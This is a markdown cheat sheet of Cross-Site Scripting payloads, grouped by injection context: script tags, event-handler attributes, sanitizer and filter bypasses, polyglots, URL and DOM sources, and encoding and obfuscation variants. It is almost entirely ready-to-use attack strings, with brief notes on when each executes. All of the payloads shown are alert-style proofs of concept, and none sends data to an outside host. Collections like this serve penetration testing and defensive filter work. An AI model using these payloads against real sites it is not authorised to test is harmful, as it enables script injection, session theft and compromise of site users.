---
title: XSS
description: >-
  Cross-Site Scripting (XSS) payloads for reflected, stored, and DOM-based
  injection points, grouped by execution context.
icon: code
layout:
  width: default
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
  anchors:
    visible: true
---

# XSS

## XSS Payloads & Filter Bypass — Cheat Sheet

{% hint style="info" %}
**What is XSS?**

Cross-Site Scripting (XSS) allows injected HTML or JavaScript to execute in a victim's browser. Payload choice depends on input context: HTML, attributes, JavaScript, URLs, or DOM sinks.
{% endhint %}

<details open>

<summary>Basic Payloads</summary>

HTML examples need a sink that parses the supplied markup and permits the relevant script or event handler. Scripts inserted through `innerHTML` do not execute as ordinary parser-inserted scripts. `document.cookie` exposes only cookies accessible to JavaScript, not `HttpOnly` cookies. CSP can separately block execution.

{% code title="Classic script injection" overflow="wrap" %}
```html
<script>alert(1)</script>
```
{% endcode %}

{% code title="Show current domain" overflow="wrap" %}
```html
<script>alert(document.domain)</script>
```
{% endcode %}

{% code title="Read accessible cookies" overflow="wrap" %}
```html
<script>alert(document.cookie)</script>
```
{% endcode %}

{% code title="Image error handler" overflow="wrap" %}
```html
<img src=x onerror=alert(1)>
```
{% endcode %}

{% code title="SVG load event" overflow="wrap" %}
```html
<svg onload=alert(1)>
```
{% endcode %}

{% code title="JavaScript URI scheme" overflow="wrap" %}
```html
javascript:alert(document.domain)
```
{% endcode %}

</details>

<details open>

<summary>Event Handlers</summary>

Load, focus, and toggle handlers depend on element insertion and browser behavior. Mouse and click handlers need the corresponding interaction; autofocus and the two-input blur pattern are not guaranteed to move focus in every page.

{% code title="Body load event" overflow="wrap" %}
```html
<body onload=alert(1)>
```
{% endcode %}

{% code title="Autofocus input" overflow="wrap" %}
```html
<input onfocus=alert(1) autofocus>
```
{% endcode %}

{% code title="Marquee start event" overflow="wrap" %}
```html
<marquee onstart=alert(1)>
```
{% endcode %}

{% code title="Details toggle event" overflow="wrap" %}
```html
<details open ontoggle=alert(1)>
```
{% endcode %}

{% code title="Video error handler" overflow="wrap" %}
```html
<video src=x onerror=alert(1)>
```
{% endcode %}

{% code title="Mouse over event" overflow="wrap" %}
```html
<div onmouseover="alert(1)">hover me</div>
```
{% endcode %}

{% code title="Mouse enter event" overflow="wrap" %}
```html
<div onmouseenter="alert(1)">hover me</div>
```
{% endcode %}

{% code title="Click handler" overflow="wrap" %}
```html
<a href="#" onclick="alert(1)">click</a>
```
{% endcode %}

{% code title="Blur with autofocus trick" overflow="wrap" %}
```html
<input onblur=alert(1) autofocus><input autofocus>
```
{% endcode %}

{% code title="Select focus event" overflow="wrap" %}
```html
<select onfocus=alert(1) autofocus>
```
{% endcode %}

{% code title="Textarea focus event" overflow="wrap" %}
```html
<textarea onfocus=alert(1) autofocus>
```
{% endcode %}

{% code title="Legacy keygen focus event" overflow="wrap" %}
```html
<keygen onfocus=alert(1) autofocus>
```
{% endcode %}

`keygen` is obsolete and is retained only as a legacy-browser example; use supported focusable controls for current-browser checks.

{% code title="Audio loadstart event" overflow="wrap" %}
```html
<audio src onloadstart=alert(1)>
```
{% endcode %}

{% code title="Form submit handler" overflow="wrap" %}
```html
<form onsubmit=alert(1)><input type=submit>
```
{% endcode %}

{% code title="Legacy object JavaScript URI probe" overflow="wrap" %}
```html
<object data="javascript:alert(1)">
```
{% endcode %}

{% code title="Void href with mouse event" overflow="wrap" %}
```html
<a href="javascript:void(0)" onmouseover=alert(1)>x</a>
```
{% endcode %}

</details>

<details open>

<summary>Filter Bypasses & Context Escapes</summary>

These variants depend on the surrounding parser or sanitizer. The nested-tag string is not a working script tag by itself; it targets transformations that remove an inner tag and leave executable markup. Quote and closing-tag fragments must match the containing attribute or JavaScript string.

{% code title="Mixed-case script tag" overflow="wrap" %}
```html
<ScRiPt>alert(1)</ScRiPt>
```
{% endcode %}

{% code title="Nested tag bypass" overflow="wrap" %}
```html
<scr<script>ipt>alert(1)</scr</script>ipt>
```
{% endcode %}

{% code title="Template literal instead of parentheses" overflow="wrap" %}
```html
<script>alert`1`</script>
```
{% endcode %}

{% code title="HTML entity encoding in handler" overflow="wrap" %}
```html
<img src=x onerror="&#97;&#108;&#101;&#114;&#116;(1)">
```
{% endcode %}

{% code title="Unicode escape in JavaScript" overflow="wrap" %}
```html
<img src=x onerror=\u0061lert(1)>
```
{% endcode %}

{% code title="Slash instead of space" overflow="wrap" %}
```html
<img/src=x onerror=alert(1)>
```
{% endcode %}

{% code title="Comment to close tag" overflow="wrap" %}
```html
<img src=x onerror=alert(1)//>
```
{% endcode %}

{% code title="SVG without whitespace" overflow="wrap" %}
```html
<svg/onload=alert(1)>
```
{% endcode %}

{% code title="Break out of an attribute" overflow="wrap" %}
```html
"><img src=x onerror=alert(1)>
```
{% endcode %}

{% code title="Break out of a JavaScript string" overflow="wrap" %}
```javascript
'-alert(1)-'
```
{% endcode %}

{% code title="Close and reopen script block" overflow="wrap" %}
```html
</script><script>alert(1)</script>
```
{% endcode %}

</details>

<details open>

<summary>Polyglots</summary>

Polyglots are context-dependent candidates, not universal bypasses. A sanitizer, CSP, or incompatible surrounding syntax can prevent execution.

{% code title="Multi-context polyglot" overflow="wrap" %}
```html
jaVasCript:/*-/*`/*\`/*'/*"/**/(/* */oNcliCk=alert() )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\x3csVg/<sVg/oNloAd=alert()//>\x3e
```
{% endcode %}

{% code title="Gareth Heyes polyglot" overflow="wrap" %}
```html
';alert(String.fromCharCode(88,83,83))//';alert(String.fromCharCode(88,83,83))//";alert(String.fromCharCode(88,83,83))//";alert(String.fromCharCode(88,83,83))//--></SCRIPT>"><SCRIPT>alert(String.fromCharCode(88,83,83))</SCRIPT>
```
{% endcode %}

{% code title="Short attribute escape polyglot" overflow="wrap" %}
```html
"><svg/onload=alert(1)>//
```
{% endcode %}

{% code title="Multi-context tag polyglot" overflow="wrap" %}
```html
javascript:/*--></title></style></textarea></script></xmp><svg/onload='+/"/+/onmouseover=1/+/[*/[]/+alert(1)//'>
```
{% endcode %}

</details>

<details open>

<summary>URL, DOM & Protocol Contexts</summary>

A URL fragment or `window.name` value is a data source, not an execution sink. The page must read it, perform any needed decoding, and pass it to an unsafe HTML or JavaScript sink. A `data:` URL needs a context that permits navigation or embedding and can run in an isolated origin; it does not automatically inherit the application's origin.

{% code title="Hash fragment injection" overflow="wrap" %}
```html
#<img src=x onerror=alert(1)>
```
{% endcode %}

{% code title="HTML data URI" overflow="wrap" %}
```html
data:text/html,<script>alert(1)</script>
```
{% endcode %}

{% code title="Base64 HTML data URI" overflow="wrap" %}
```html
data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==
```
{% endcode %}

{% code title="window.name injection" overflow="wrap" %}
```javascript
window.name='<script>alert(1)</script>'
```
{% endcode %}

{% code title="Location assignment" overflow="wrap" %}
```javascript
document.location="javascript:alert(1)"
```
{% endcode %}

</details>

<details open>

<summary>Encoding & Obfuscation</summary>

Encoding is useful only when a later stage performs the matching decoding. HTML entities for angle brackets render as text rather than becoming script tags in that same HTML parse. Hexadecimal and Unicode escapes below are representations intended for a JavaScript string context; they are not standalone JavaScript programs.

{% code title="URL-encoded script tag" overflow="wrap" %}
```text
%3Cscript%3Ealert(1)%3C/script%3E
```
{% endcode %}

{% code title="Double URL-encoded script tag" overflow="wrap" %}
```text
%253Cscript%253Ealert(1)%253C/script%253E
```
{% endcode %}

{% code title="Hexadecimal HTML entities" overflow="wrap" %}
```html
&#x3C;script&#x3E;alert(1)&#x3C;/script&#x3E;
```
{% endcode %}

{% code title="Decimal HTML entities" overflow="wrap" %}
```html
&#60;script&#62;alert(1)&#60;/script&#62;
```
{% endcode %}

{% code title="JavaScript hexadecimal escape" overflow="wrap" %}
```text
\x3cscript\x3ealert(1)\x3c/script\x3e
```
{% endcode %}

{% code title="JavaScript Unicode escape" overflow="wrap" %}
```text
\u003cscript\u003ealert(1)\u003c/script\u003e
```
{% endcode %}

{% code title="Base64 decoded with eval" overflow="wrap" %}
```html
<script>eval(atob("YWxlcnQoMSk="))</script>
```
{% endcode %}

{% code title="String.fromCharCode with eval" overflow="wrap" %}
```html
<script>eval(String.fromCharCode(97,108,101,114,116,40,49,41))</script>
```
{% endcode %}

</details>
